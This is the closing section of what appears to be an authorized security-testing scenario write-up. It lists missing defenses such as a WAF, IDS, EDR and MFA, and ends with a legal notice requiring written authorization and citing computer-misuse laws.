### Defensive Gaps Identified

- ❌ No web application firewall (WAF)
- ❌ No intrusion detection system (IDS)
- ❌ No endpoint detection and response (EDR)
- ❌ Insufficient logging and monitoring
- ❌ No network segmentation
- ❌ Missing security patches
- ❌ Weak password policies
- ❌ No multi-factor authentication (MFA)

---

## ⚠️ Legal & Ethical Notice

**This scenario is for AUTHORIZED SECURITY TESTING ONLY.**

All techniques demonstrated require:
✅ Written authorization from asset owner
✅ Clearly defined scope and rules of engagement
✅ Professional liability insurance
✅ Emergency contact procedures
✅ Legal review of engagement terms

Unauthorized use of these techniques is **ILLEGAL** and may result in criminal prosecution under:
- Computer Fraud and Abuse Act (CFAA) - USA
- Computer Misuse Act - UK
- Criminal Code - Canada
- Similar laws in other jurisdictions

**Use responsibly. Get authorization. Improve defenses.**

---

**END OF SCENARIO 7**
